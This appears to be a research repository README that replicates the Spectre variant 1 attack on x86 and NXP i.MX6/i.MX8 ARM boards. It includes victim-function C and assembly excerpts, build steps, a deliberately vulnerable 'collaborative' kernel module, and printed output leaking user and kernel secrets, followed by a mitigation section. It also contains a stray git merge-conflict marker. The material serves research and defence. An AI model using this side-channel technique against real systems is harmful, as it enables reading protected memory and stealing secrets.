# Spectre replication on imx

## Brief explanation of the exploit
*The following is extracted from linux kernel [documentation](https://elixir.bootlin.com/linux/v4.16-rc1/source/Documentation/speculation.txt),*
and illustrates well the exploit concept.

To improve performance and minimize average latencies, many contemporary CPUs
employ speculative execution techniques such as branch prediction, performing
work which may be discarded at a later stage.

Typically speculative execution cannot be observed from architectural state,
such as the contents of registers. However, in some cases it is possible to
observe its impact on microarchitectural state, such as the presence or
absence of data in caches. Such state may form side-channels which can be
observed to extract secret information.

For example, in the presence of branch prediction, it is possible for bounds
checks to be ignored by code which is speculatively executed. Consider the
following code:

	int load_array(int *array, unsigned int idx) {
		if (idx >= MAX_ARRAY_ELEMS)
			return 0;
		else
			return array[idx];
	}

It is possible that a CPU mis-predicts the conditional branch, and
speculatively loads array[idx], even if idx >= MAX_ARRAY_ELEMS. This value
will subsequently be discarded, but the speculated load may affect
microarchitectural state which can be subsequently measured.

More complex sequences involving multiple dependent memory accesses may result
in sensitive information being leaked. Consider the following code, building
on the prior example:

	int load_dependent_arrays(int *arr1, int *arr2, int idx)
	{
		int val1, val2,

		val1 = load_array(arr1, idx);
		val2 = load_array(arr2, val1);

		return val2;
	}

Under speculation, the first call to load_array() may return the value of an
out-of-bounds address, while the second call will influence microarchitectural
state dependent on this value. This may provide an arbitrary read primitive.

## Brief description of the exploit
### Architecture supported ###
The code is as much as possible architecture agnostic.
The supported architectures are:
+ x86
+ armv7

### Timing measurement method selection
Measuring the time to load an address, and estimate the  with reasonable accuracy can be achieved
in several ways.
Those different methods have thus a different implementation of the function:

	uint64_t timed_read(void *)

This function reports the number of cycles elapsed to read a memory address
content.

#### Use of hardware counter
##### x86
The x86 platform exposes its Time Stamp Counter (aka tsc) through a dedicated instruction,
(rdtsc) and does not require privileged mode.
##### ARM
The most hardware accurate counter is the cycle counter in each Performance Monitoring Unit (aka pmu),
but can't be read from user mode without tweaking the pmu configuration register.
Hence, a kernel patch is required to enable the cycle counters and enable their access from user land.

#### Use of a dedicated counting thread
A thread, scheduled on another core, which continuously increments a variable can be used
as monotonic counter. Despite the counter accuracy is pretty low, cache hit and miss can be distinguished.

Using such method does not require any privileged mode, and hence is a good candidate for a real hack.

#### Use of a libc gettimeofday
gettimeofday() is usually accelerated on modern linux system
thanks to the Virtual Dynamic Shared object,aka [VDSO](http://man7.org/linux/man-pages/man7/vdso.7.html).
The kernel exposes some syscalls through this shared library,
preventing a heavy context switch and its associated measuring noise.

This helps to provide a ns/us accuracy considering the latency introduced
by the system call should be negligible (assuming the system call latency is roughly constant).

#### Calibrating the side channel
The exploit measures the cache hit and miss time, through a simple calibration
routine, and determine a threshold used during voting process.

#### Observations

All techniques mentioned above are working with roughly the same level of
accuracy on x86.
On armv7 (imx6q platform) and armv8 (imx8qm platform), only hardware counters are demonstrating reliable results with
default platform configuration. Disabling the L2 cache helps to improve results
with all methods.

### Victim function ###

Our victim function implements the following as in the original spectre
publication:

	void victim_function(size_t x) {
		if (x < *array1_size) {
			temp &= array2[array1[x] * ARRAY2_CHAR_SIZE];
		}
	}

On a x86 recent platform (i7-6820HQ), there is no obvious impact of the compiler
optimization on the exploit success rate. A reasonable explanation is deepest
LLC and quite big cache size compared to embedded platforms.

Nevertheless, on ARM platforms, the exploit success rate is really dependent on
the victim function implementation.
Since the cache are pretty small, evictions rate is more important and it has
been proven preferrable to avoid load instruction in the speculative secret leak
path.
Compiler optimization level -Os  has demonstrated the best result.

Adding more features to the exploit code is getting the exploit reliability worse.
For example, such assembly does not behave the same depending on the remaining code exploit

	00011584 <victim_function>:
	   11584:	e59f3038 	ldr	r3, [pc, #56]	; 115c4 <victim_function+0x40>
	   11588:	e5933000 	ldr	r3, [r3]
	   1158c:	e5933000 	ldr	r3, [r3]
	   11590:	e1530000 	cmp	r3, r0
	   11594:	912fff1e 	bxls	lr
	   11598:	e59f3028 	ldr	r3, [pc, #40]	; 115c8 <victim_function+0x44>
	   1159c:	e59f2028 	ldr	r2, [pc, #40]	; 115cc <victim_function+0x48>
	   115a0:	e5933000 	ldr	r3, [r3]
	   115a4:	e7d31000 	ldrb	r1, [r3, r0]
	   115a8:	e59f3020 	ldr	r3, [pc, #32]	; 115d0 <victim_function+0x4c>
	   115ac:	e5933000 	ldr	r3, [r3]
	   115b0:	e7d33481 	ldrb	r3, [r3, r1, lsl #9]
	   115b4:	e5d21000 	ldrb	r1, [r2]
	   115b8:	e0033001 	and	r3, r3, r1
	   115bc:	e5c23000 	strb	r3, [r2]
	   115c0:	e12fff1e 	bx	lr
	   115c4:	000224c0 	.word	0x000224c0
	   115c8:	000224bc 	.word	0x000224bc
	   115cc:	000224ac 	.word	0x000224ac
	   115d0:	000224b8 	.word	0x000224b8


Hence, optimizing the victim routine in assembly has been required to get
reliable and reproductible results.

	   asm volatile (
	       "LDR R1, =array1_size\n\t"
	       "LDR R2, =array1\n\t"
	       "LDR R3, =array2\n\t"
	       "LDR R3, [R3]\n\t"
	       "LDR R2, [R2]\n\t"
	       "LDR R1, [R1]\n\t"
	       "LDR R1, [R1]\n\t"
	       "CMP R1, R0\n\t"
	       "BXLS LR\n\t"
	       "LDRB R0, [R2, R0]\n\t"
	       "LDRB R0, [R3, R0, LSL #9]\n\t"
	       "LDR  R3, =temp\n\t"
	       "MOV  R2, R3\n\t"
	       "LDRB R3, [R3]\n\t"
	       "AND  R3, R3, R0\n\t"
	       "STRB R3, [R2]\n\t"
	       "BX LR\n\t"
	       );

The trick is to prevent memory access in the speculative path.

## Setup Build environment
### Fetch the source
+ Clone the repository and install udev rule
```
~$ https://github.com/xroumegue/spectre.git
~$ cd spectre
spectre$ sudo cp victim/99-spectre.rules /etc/udev/rules.d
spectre$ sudo systemctl restart udev
```

### imx6
Checkout a imx6 kernel on imx_4.9.11_1.0.0_ga, and apply the patches in
patches folder.

```
spectre$ git clone https://github.com/nxp-imx/linux-imx.git
spectre$ cd linux-imx
linux-imx$ git checkout imx_4.9.11_1.0.0_ga
linux-imx$ git am ../patches/*\**
linux-imx$ make
linux-imx$ export KDIR=$(pwd)
```


### imx8
####  Build the kernel
+ Checkout a imx8qm kernel

```
spectre$ git clone https://github.com/nxp-imx/linux-imx.git
spectre$ cd linux-imx
linux-imx$ git checkout imx_4.9.51_imx8_beta2
linux-imx$ export KDIR=$(pwd)
linux-imx$ export CROSS_COMPILE=aarch64-linux-gnu-
linux-imx$ make -j$(nproc) Image dtbs modules
```

####  Build the performance monitoring unit kernel module
+ Chdir to the pmu folder and build the kernel module to enable and authorize
performance monitoring counter use from userspace

```
pmu$ make \
  -C "${KDIR}" \
  M=$PWD \
  ARCH=arm64 \
  CROSS_COMPILE="${CROSS_COMPILE}" \
  modules
```

## Building
#### Selecting the measurement method
A compiler switch COUNTER selects the timing measurement method:
* COUNTER=HW for selecting the hardware counter method
* COUNTER=THREAD for selecting the counting thread method
* COUNTER=POSIX for selecting the libc method

For example,
```
spectre$ make COUNTER=THREAD
```

### Building examples
### x86
```
spectre$ make
```

### ARMv7 (imx6)

```
spectre$ CROSS_COMPILE=arm-linux-gnueabihf-
spectre$ make CROSS_COMPILE=$CROSS_COMPILE CC=${CROSS_COMPILE}gcc KDIR=${KDIR} ARCH=arm clean
spectre$ make CROSS_COMPILE=$CROSS_COMPILE CC=${CROSS_COMPILE}gcc KDIR=${KDIR} ARCH=arm all
```

### ARMv8 (imx8 - cortex A72)

```
spectre$ CROSS_COMPILE=aarch64-linux-gnu-
spectre$ make CROSS_COMPILE=$CROSS_COMPILE CC=${CROSS_COMPILE}gcc KDIR=${KDIR} ARCH=arm64 clean
spectre$ make CROSS_COMPILE=$CROSS_COMPILE CC=${CROSS_COMPILE}gcc KDIR=${KDIR} ARCH=arm64 all
```

## Running the exploit
### Spectre Variant 1
#### Leaking userspace secret
Run the spectre application, without having loaded the spectre_victim kernel
module.

+ Unload the module if previously loaded.
```
spectre$ lsmod | grep spectre_victim && sudo rmmod spectre_victim
```

+ Run the exploit
```
spectre$ ./spectre
Reading 40 bytes:
Reading at malicious_x = 0xffffffffffdff248... Success: 0x54=’T’ score=25 (second best: 0x00 score=10)
Reading at malicious_x = 0xffffffffffdff249... Success: 0x68=’h’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff24a... Success: 0x65=’e’ score=33 (second best: 0x00 score=14)
Reading at malicious_x = 0xffffffffffdff24b... Success: 0x20=’ ’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff24c... Success: 0x4D=’M’ score=475 (second best: 0x00 score=235)
Reading at malicious_x = 0xffffffffffdff24d... Success: 0x61=’a’ score=21 (second best: 0x01 score=8)
Reading at malicious_x = 0xffffffffffdff24e... Success: 0x67=’g’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff24f... Success: 0x69=’i’ score=555 (second best: 0x6A score=275)
Reading at malicious_x = 0xffffffffffdff250... Success: 0x63=’c’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff251... Success: 0x20=’ ’ score=165 (second best: 0x00 score=80)
Reading at malicious_x = 0xffffffffffdff252... Success: 0x57=’W’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff253... Success: 0x6F=’o’ score=65 (second best: 0x01 score=30)
Reading at malicious_x = 0xffffffffffdff254... Success: 0x72=’r’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff255... Success: 0x64=’d’ score=59 (second best: 0x00 score=27)
Reading at malicious_x = 0xffffffffffdff256... Success: 0x73=’s’ score=51 (second best: 0x00 score=23)
Reading at malicious_x = 0xffffffffffdff257... Success: 0x20=’ ’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff258... Success: 0x61=’a’ score=77 (second best: 0x00 score=36)
Reading at malicious_x = 0xffffffffffdff259... Success: 0x72=’r’ score=19 (second best: 0x01 score=7)
Reading at malicious_x = 0xffffffffffdff25a... Success: 0x65=’e’ score=93 (second best: 0x01 score=44)
Reading at malicious_x = 0xffffffffffdff25b... Success: 0x20=’ ’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff25c... Unclear: 0x53=’S’ score=999 (second best: 0x54 score=696)
Reading at malicious_x = 0xffffffffffdff25d... Success: 0x71=’q’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff25e... Success: 0x75=’u’ score=53 (second best: 0x01 score=24)
Reading at malicious_x = 0xffffffffffdff25f... Success: 0x65=’e’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff260... Success: 0x61=’a’ score=51 (second best: 0x00 score=23)
Reading at malicious_x = 0xffffffffffdff261... Success: 0x6D=’m’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff262... Unclear: 0x69=’i’ score=999 (second best: 0x00 score=580)
Reading at malicious_x = 0xffffffffffdff263... Success: 0x73=’s’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff264... Success: 0x68=’h’ score=265 (second best: 0x00 score=130)
Reading at malicious_x = 0xffffffffffdff265... Success: 0x20=’ ’ score=39 (second best: 0x00 score=17)
Reading at malicious_x = 0xffffffffffdff266... Success: 0x4F=’O’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff267... Success: 0x73=’s’ score=181 (second best: 0x00 score=88)
Reading at malicious_x = 0xffffffffffdff268... Success: 0x73=’s’ score=105 (second best: 0x01 score=50)
Reading at malicious_x = 0xffffffffffdff269... Success: 0x69=’i’ score=151 (second best: 0x6A score=73)
Reading at malicious_x = 0xffffffffffdff26a... Success: 0x66=’f’ score=23 (second best: 0x01 score=9)
Reading at malicious_x = 0xffffffffffdff26b... Success: 0x72=’r’ score=23 (second best: 0x00 score=9)
Reading at malicious_x = 0xffffffffffdff26c... Success: 0x61=’a’ score=71 (second best: 0x00 score=33)
Reading at malicious_x = 0xffffffffffdff26d... Success: 0x67=’g’ score=187 (second best: 0x00 score=91)
Reading at malicious_x = 0xffffffffffdff26e... Success: 0x65=’e’ score=2
Reading at malicious_x = 0xffffffffffdff26f... Success: 0x2E=’.’ score=23 (second best: 0x01 score=9)
```

### Leaking a kernel secret through a kernel victim (gadget)
#### Overall description ####
The main actors of the attack are the following:
+ An offensive code running in a unprivileged mode, interacts with the kernel
through legal mechanisms, such as syscalls.

+ A victim, the attacker wants to guess a secret.

+ A gadget, running in kernel mode the attacker will use to leak the secret.

You can basically split the exploit in 3 important steps.
The collaborative kernel module aims to demonstrate those.

#### Characterizing the victim secret ####
You obviously need to figure out the address of the secret you want to leak,
and this might not be so trivial with recent kernels implementing Kernel Address
Space Layout Randomization aka [KASLR](https://lwn.net/Articles/569635/)

This steps is illustrated through the reading of a dedicated sysfs file of this extremely
collaborative kernel driver. The payload of this file is the malicious offset to
use, followed by the secret.

```
spectre$ cat /sys/kernel/spectre/secret
6e9db8b6ce58 The quick brown fox jumps over the lazy dog.
```

#### Control the gadget ####
The attacker must figure out how to control the exploit parameter,
and how to measure the side channel.

The gadget device memory map is mmapable so the attacker can control the malicious
offset, and exploit the side channel through array2 from userspace.


#### Run the attack ####
Attacker exercises the gadget so that the secret is leaked through the side channel.

Such step requires 3 actions:
+ Initialize the side channel
Depending on the side channel method (flush and reload, or prime and probe),
the offensive code prepares the side channel forcing cache flushes or cache
filling.

+ Prepare the race condition parameters.
Since the exploit is based on a race condition happening during speculative
execution, the attacker must ensure the out of bounds check will be as slow as
possible, and the speculative code execution will be as quick as possible so the
leak can happen.

+ Exercise the gadget and measure the side channel.

This is through done a sysfs file read (no matter the output of the read).

```
spectre$ cat /sys/kernel/spectre/gadget
6e9db8b6ce83
```


#### Running the exploit
+ Load the "collaborative" module
```
spectre$ sudo insmod victim/spectre_victim.ko
```

+ Check the permission on device node
```
spectre$ ls -l /dev/spectre
crw-rw-rw- 1 root root 10, 52 Feb  8 15:17 /dev/spectre
```

+ If device node is not other writeable, you can change the permission:
```
spectre$ chmod 666 /dev/spectre
```

+ Run the exploit
```
spectre$ ./spectre
Reading 44 bytes:
Reading at malicious_x = 0x6e9db8b6ce58... Success: 0x54=’T’ score=2
Reading at malicious_x = 0x6e9db8b6ce59... Unclear: 0x68=’h’ score=999 (second best: 0x69 score=935)
Reading at malicious_x = 0x6e9db8b6ce5a... Success: 0x65=’e’ score=7 (second best: 0x0C score=1)
Reading at malicious_x = 0x6e9db8b6ce5b... Unclear: 0x20=’ ’ score=999 (second best: 0x24 score=783)
Reading at malicious_x = 0x6e9db8b6ce5c... Success: 0x71=’q’ score=7 (second best: 0x0A score=1)
Reading at malicious_x = 0x6e9db8b6ce5d... Success: 0x75=’u’ score=2
Reading at malicious_x = 0x6e9db8b6ce5e... Success: 0x69=’i’ score=2
Reading at malicious_x = 0x6e9db8b6ce5f... Success: 0x63=’c’ score=2
Reading at malicious_x = 0x6e9db8b6ce60... Success: 0x6B=’k’ score=13 (second best: 0x6C score=4)
Reading at malicious_x = 0x6e9db8b6ce61... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce62... Success: 0x62=’b’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce63... Success: 0x72=’r’ score=2
Reading at malicious_x = 0x6e9db8b6ce64... Success: 0x6F=’o’ score=2
Reading at malicious_x = 0x6e9db8b6ce65... Success: 0x77=’w’ score=2
Reading at malicious_x = 0x6e9db8b6ce66... Success: 0x6E=’n’ score=7 (second best: 0x0A score=1)
Reading at malicious_x = 0x6e9db8b6ce67... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce68... Success: 0x66=’f’ score=2
Reading at malicious_x = 0x6e9db8b6ce69... Success: 0x6F=’o’ score=2
Reading at malicious_x = 0x6e9db8b6ce6a... Success: 0x78=’x’ score=7 (second best: 0x79 score=1)
Reading at malicious_x = 0x6e9db8b6ce6b... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce6c... Success: 0x6A=’j’ score=2
Reading at malicious_x = 0x6e9db8b6ce6d... Success: 0x75=’u’ score=2
Reading at malicious_x = 0x6e9db8b6ce6e... Success: 0x6D=’m’ score=2
Reading at malicious_x = 0x6e9db8b6ce6f... Success: 0x70=’p’ score=7 (second best: 0x71 score=1)
Reading at malicious_x = 0x6e9db8b6ce70... Success: 0x73=’s’ score=2
Reading at malicious_x = 0x6e9db8b6ce71... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce72... Success: 0x6F=’o’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce73... Success: 0x76=’v’ score=2
Reading at malicious_x = 0x6e9db8b6ce74... Success: 0x65=’e’ score=2
Reading at malicious_x = 0x6e9db8b6ce75... Success: 0x72=’r’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce76... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce77... Success: 0x74=’t’ score=2
Reading at malicious_x = 0x6e9db8b6ce78... Success: 0x68=’h’ score=131 (second best: 0x69 score=63)
Reading at malicious_x = 0x6e9db8b6ce79... Success: 0x65=’e’ score=2
Reading at malicious_x = 0x6e9db8b6ce7a... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce7b... Success: 0x6C=’l’ score=2
Reading at malicious_x = 0x6e9db8b6ce7c... Success: 0x61=’a’ score=7 (second best: 0x0B score=1)
Reading at malicious_x = 0x6e9db8b6ce7d... Success: 0x7A=’z’ score=2
Reading at malicious_x = 0x6e9db8b6ce7e... Success: 0x79=’y’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce7f... Success: 0x20=’ ’ score=7 (second best: 0x21 score=1)
Reading at malicious_x = 0x6e9db8b6ce80... Success: 0x64=’d’ score=2
Reading at malicious_x = 0x6e9db8b6ce81... Success: 0x6F=’o’ score=2
Reading at malicious_x = 0x6e9db8b6ce82... Success: 0x67=’g’ score=7 (second best: 0x09 score=1)
Reading at malicious_x = 0x6e9db8b6ce83... Success: 0x2E=’.’ score=2
```

Note the kernel secret .i.e. "The quick brown fox jumps over the lazy dog." is
different than the userspace secret .i.e. "The Magic Words are squeamish
Ossifrage."

##### imx8qm

Only the cortex-A72 is vulnerable to the attack, so you have to be sure to get
the exploit running on the cortex-A72 core.
You can achieve this using taskset linux utilities to pin the process to the
desired cores, such as (assuming cortex-A72 cores are on core4/5):

```
spectre$ insmod armv8_pmu.ko
spectre$ taskset 30 ./spectre
```

## Mitigations ##
### Spectre Variant 1 ###

*The following is extracted from linux kernel [documentation](https://elixir.bootlin.com/linux/v4.16-rc1/source/Documentation/speculation.txt)*
and the same applies for userspace mitigation.

The kernel provides a generic API to ensure that bounds checks are respected
even under speculation. Architectures which are affected by speculation-based
side-channels are expected to implement these primitives.

The nospec_array_ptr() helper in <asm/barrier.h> can be used to prevent
information from being leaked via side-channels.

A call to nospec_array_ptr(arr, idx, sz) returns a sanitized pointer to
arr[idx] only if idx falls in the [0, sz) interval. When idx < 0 or idx > sz,
NULL is returned. Additionally, nospec_array_ptr() an out-of-bounds poitner is
not propagated to code which is speculatively executed.

This can be used to protect the earlier load_array() example:

	int load_array(int *array, unsigned int idx)
	{
		int *elem;

		elem = nospec_array_ptr(array, idx, MAX_ARRAY_ELEMS);
		if (elem)
			return *elem;
		else
			return 0;
	}

This can also be used in situations where multiple fields on a structure are
accessed:

	struct foo array[SIZE];
	int a, b;

	void do_thing(int idx)
	{
		struct foo *elem;

		elem = nospec_array_ptr(array, idx, SIZE);
		if (elem) {
			a = elem->field_a;
			b = elem->field_b;
		}
	}

It is imperative that the returned pointer is used. Pointers which are
generated separately are subject to a number of potential CPU and compiler
optimizations, and may still be used speculatively. For example, this means
that the following sequence is unsafe:

	struct foo array[SIZE];
	int a, b;

	void do_thing(int idx)
	{
		if (nospec_array_ptr(array, idx, SIZE) != NULL) {
			// unsafe as wrong pointer is used
			a = array[idx].field_a;
			b = array[idx].field_b;
		}
	}

Similarly, it is unsafe to compare the returned pointer with other pointers,
as this may permit the compiler to substitute one pointer with another,
permitting speculation. For example, the following sequence is unsafe:

	struct foo array[SIZE];
	int a, b;

	void do_thing(int idx)
	{
		struct foo *elem = nospec_array_ptr(array, idx, size);

		// unsafe due to pointer substitution
		if (elem == &array[idx]) {
			a = elem->field_a;
			b = elem->field_b;
		}
	}


**To summarize, Spectre variant 1 mitigation requires to identify code snippets implementing out of bonds array checks, and patch them using freshly safe builtin primitives, provided either by the compiler, or a custom library.**

So far (AFAIK), there is no way to automate the weak code snippets seeking.

#### Linux kernel ####
[ARM Patches](https://lkml.org/lkml/2018/1/3/754) have been merged during v4.16-rc1 merge window,
which adds a 'builtin barrier', called nospec_array_ptr(array, index, array_size) to ensure no speculation are taking place in construct implementing out-of-bounds checking.

#### Compiler ####
A builtin function '__load___no_speculate' should be added to [GCC](https://gcc.gnu.org/ml/gcc-patches/2018-01/msg00205.html) and [LLVM](https://reviews.llvm.org/D41760),
aiming to implement safely a out-bounds check.


#### Userspace header ####
ARM provides an [header file](https://github.com/arm-software/speculation-barrier) containing wrapper around the 'load no speculate'
builtin function.

#### Enabling the mitigations ####
Add MITIGATION=1 to make arguments, such as
```
make MITIGATION=1
```

Please note those mitigations are supported so far only on ARM architecture
exploit variants.

Kernel gadget uses the kernel builtin nospec_array_ptr, and userspace victim
function uses the ARM header builtin routine in this configuration.

<<<<<<< HEAD
Compile spectre for x86:
make
=======
>>>>>>> 011552b (README: Elaborate the build and reproduction steps.)
